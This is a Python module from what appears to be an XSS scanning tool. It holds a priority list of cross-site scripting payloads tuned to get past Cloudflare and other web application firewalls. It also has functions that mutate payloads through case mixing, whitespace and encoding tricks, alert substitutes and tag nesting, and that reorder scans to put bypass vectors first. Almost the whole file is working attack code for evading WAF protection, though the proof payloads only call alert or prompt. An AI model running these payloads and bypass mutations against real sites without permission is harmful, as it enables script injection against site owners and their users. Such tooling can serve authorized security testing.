"""Aggressive WAF / Cloudflare-oriented XSS payload mutations and strategy.

Used when target intelligence reports WAF signals (especially Cloudflare).
Goal: raise true-positive rate against common managed rules without flooding
the scan with useless noise. All variants stay browser-executable when the
reflection context allows execution.
"""

from __future__ import annotations

import functools
import html
import re
import urllib.parse

from .utils import unique_lines

# Payloads known to often survive Cloudflare managed rulesets when reflected
# into HTML/attribute contexts. Short, high-signal, no external script loads.
CLOUDFLARE_PRIORITY_PAYLOADS = [
    # Slash / no-space tags
    "<svg/onload=alert(1)>",
    "<img/src=x onerror=alert(1)>",
    "<details/open/ontoggle=alert(1)>",
    "<svg/onload=prompt(8)>",
    "<img/src=x onerror=prompt(8)>",
    # Attribute breakouts + slash
    "\"><svg/onload=alert(1)>",
    "'><svg/onload=alert(1)>",
    "\"><img/src=x onerror=alert(1)>",
    "'><img/src=x onerror=alert(1)>",
    # Whitespace / control-char event separators (often pass naive filters)
    "<img src=x onerror\t=alert(1)>",
    "<img src=x onerror\n=alert(1)>",
    "<svg onload\t=alert(1)>",
    "<img src=x onerror%09=alert(1)>",
    "<img src=x onerror%0a=alert(1)>",
    # Case / mixed event names
    "<svg oNlOaD=alert(1)>",
    "<img src=x OnErRoR=alert(1)>",
    "<details open OnToGgLe=alert(1)>",
    # Autofocus / interaction that still confirms in browser
    "\" autofocus onfocus=alert(1) x=\"",
    "' autofocus onfocus=alert(1) x='",
    "\" onfocus=alert(1) autofocus x=\"",
    # Nested / less common vectors
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    "<math><mtext></mtext></math><svg onload=alert(1)>",
    "<iframe srcdoc=<svg/onload=alert(1)>>",
    # Script breakouts that stay short
    "</script><svg/onload=alert(1)>",
    "';</script><svg/onload=alert(1)>",
    "\";</script><svg/onload=alert(1)>",
    # JS expression style (script / JSON-ish contexts)
    "';alert(1)//",
    "\";alert(1)//",
    "-alert(1)-",
    # prompt/confirm (sometimes less blocked than alert)
    "<svg/onload=confirm(1)>",
    "<img/src=x onerror=confirm(1)>",
    "<svg/onload=prompt`8`>",
]

# Extra forced positions when Cloudflare / generic WAF is detected (1-based).
WAF_FORCED_POSITIONS = [
    (1, "<svg/onload=alert(1)>"),
    (2, "<img/src=x onerror=alert(1)>"),
    (3, "\"><svg/onload=alert(1)>"),
    (4, "'><svg/onload=alert(1)>"),
    (5, "<details/open/ontoggle=alert(1)>"),
    (6, "<svg oNlOaD=alert(1)>"),
    (7, "<img src=x onerror%09=alert(1)>"),
    (8, "</script><svg/onload=alert(1)>"),
    (9, "\" autofocus onfocus=alert(1) x=\""),
    (10, "<svg><animate onbegin=alert(1) attributeName=x dur=1s>"),
]


def is_cloudflare_signal(waf_signals: list[str] | None) -> bool:
    if not waf_signals:
        return False
    blob = " ".join(waf_signals).lower()
    return "cloudflare" in blob or "cf-ray" in blob or "cf-cache" in blob


def is_waf_present(waf_signals: list[str] | None) -> bool:
    return bool(waf_signals)


@functools.lru_cache(maxsize=8192)
def _waf_mutations_cached(payload: str) -> tuple[str, ...]:
    """Generate Cloudflare / WAF-oriented variants of one payload."""
    decoded = html.unescape(urllib.parse.unquote_plus(payload))
    variants: list[str] = [payload]
    if decoded != payload:
        variants.append(decoded)

    lower = decoded.lower()

    # 1) Tag name / space → slash (classic CF bypass shape)
    if decoded.startswith("<") and " " in decoded[:40]:
        variants.append(re.sub(r"^<([a-z0-9]+)\s+", r"<\1/", decoded, count=1, flags=re.I))
        variants.append(decoded.replace(" ", "/", 1))

    # 2) Event-handler separators: tab, LF, CR, encoded whitespace
    for event in ("onload", "onerror", "onfocus", "ontoggle", "onbegin", "onstart", "onclick"):
        if event not in lower:
            continue
        # original case preserved via re.I replace on pattern
        pattern = re.compile(re.escape(event) + r"\s*=", re.I)
        variants.append(pattern.sub(lambda m: m.group(0).replace("=", "\t="), decoded, count=1))
        variants.append(pattern.sub(lambda m: m.group(0).replace("=", "\n="), decoded, count=1))
        variants.append(pattern.sub(lambda m: m.group(0).replace("=", "%09="), decoded, count=1))
        variants.append(pattern.sub(lambda m: m.group(0).replace("=", "%0a="), decoded, count=1))
        variants.append(pattern.sub(lambda m: m.group(0).replace("=", "%0d="), decoded, count=1))
        variants.append(pattern.sub(lambda m: m.group(0).replace("=", "/**/="), decoded, count=1))
        # Mixed case event
        mixed = event[:2] + event[2:].upper()
        variants.append(re.sub(event, mixed, decoded, count=1, flags=re.I))
        # Full weird case
        weird = "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(event))
        variants.append(re.sub(event, weird, decoded, count=1, flags=re.I))

    # 3) alert → confirm / prompt / template / bracket notation
    if "alert(1)" in decoded:
        for repl in (
            "confirm(1)",
            "prompt(8)",
            "prompt`8`",
            "(alert)(1)",
            "alert`1`",
            "top['alert'](1)",
            "window['alert'](1)",
            "self['alert'](1)",
            "parent['alert'](1)",
            "this['alert'](1)",
            "frames['alert'](1)",
            "[].constructor.constructor('alert(1)')()",
        ):
            variants.append(decoded.replace("alert(1)", repl))

    # 4) Optional HTML comment noise inside tags (some rule sets choke)
    if re.search(r"\bon[a-z]+\s*=", decoded, re.I):
        variants.append(re.sub(r"(?i)(on[a-z]+)\s*=", r"\1=<!-- -->", decoded, count=1))

    # 5) Double / selective percent encoding of critical chars (still often decoded by app)
    if any(ch in decoded for ch in "<>\"'"):
        variants.append(urllib.parse.quote(decoded, safe=""))
        # Encode only < > " '
        selective = (
            decoded.replace("<", "%3C")
            .replace(">", "%3E")
            .replace('"', "%22")
            .replace("'", "%27")
        )
        if selective != decoded:
            variants.append(selective)
        # Encode spaces as %20 / +
        variants.append(decoded.replace(" ", "%20"))
        variants.append(decoded.replace(" ", "+"))

    # 6) Attribute breakout prefixes if missing
    if decoded.startswith("<") and not decoded.startswith(('"', "'", "`")):
        variants.extend([f'">{decoded}', f"'>{decoded}", f"`>{decoded}"])

    # 7) SVG/Math nesting wrappers for plain tags
    if decoded.startswith("<svg") or decoded.startswith("<img"):
        variants.append(f"<math>{decoded}</math>")
        if decoded.startswith("<svg"):
            variants.append(decoded.replace("<svg", "<svg><g", 1) + "</g>" if "</svg>" not in decoded else decoded)

    return tuple(unique_lines(v for v in variants if v and 2 <= len(v) <= 500))


def waf_mutations(payload: str) -> list[str]:
    return list(_waf_mutations_cached(payload))


def expand_with_waf_bypass(payloads: list[str], waf_signals: list[str] | None, smart: bool = True) -> list[str]:
    """Expand a payload list with WAF-oriented variants when signals are present."""
    base = list(payloads)
    if not is_waf_present(waf_signals):
        return base

    expanded: list[str] = []
    # Inject CF priority set at the front when Cloudflare is seen
    if is_cloudflare_signal(waf_signals):
        expanded.extend(CLOUDFLARE_PRIORITY_PAYLOADS)
    else:
        # Generic WAF: still prefer short slash-style vectors
        expanded.extend(CLOUDFLARE_PRIORITY_PAYLOADS[:12])

    for payload in base:
        expanded.append(payload)
        if smart:
            expanded.extend(waf_mutations(payload))

    return unique_lines(expanded)


def order_payloads_for_waf(
    payloads: list[str],
    contexts: set[str],
    waf_signals: list[str] | None,
    score_fn,
) -> list[str]:
    """Score + order payloads, then force WAF-priority vectors to the front."""
    scored = [(score_fn(payload, contexts), index, payload) for index, payload in enumerate(payloads)]
    scored.sort(key=lambda item: (-item[0], item[1]))
    ordered = [payload for _, _, payload in scored]

    if not is_waf_present(waf_signals):
        return ordered

    forced = WAF_FORCED_POSITIONS
    if not is_cloudflare_signal(waf_signals):
        forced = WAF_FORCED_POSITIONS[:6]

    for position, payload in forced:
        ordered = [item for item in ordered if item != payload]
        ordered.insert(max(0, position - 1), payload)

    # Ensure remaining CF priority payloads stay near the top
    if is_cloudflare_signal(waf_signals):
        for payload in reversed(CLOUDFLARE_PRIORITY_PAYLOADS):
            if payload in ordered:
                ordered = [item for item in ordered if item != payload]
                ordered.insert(0, payload)

    return ordered


def waf_strategy_notes(waf_signals: list[str] | None) -> list[str]:
    if not waf_signals:
        return []
    notes = [
        "WAF signals present: enabling aggressive bypass mutations (slash tags, whitespace event separators, case mixing, confirm/prompt).",
    ]
    if is_cloudflare_signal(waf_signals):
        notes.append(
            "Cloudflare fingerprint detected: prioritizing CF-oriented short vectors "
            "(<svg/onload>, <img/src=x onerror>, %09/%0a event separators, mixed-case handlers)."
        )
    notes.append(
        "Prefer browser confirmation on candidates; reflection alone under WAF is not treated as confirmed."
    )
    return notes
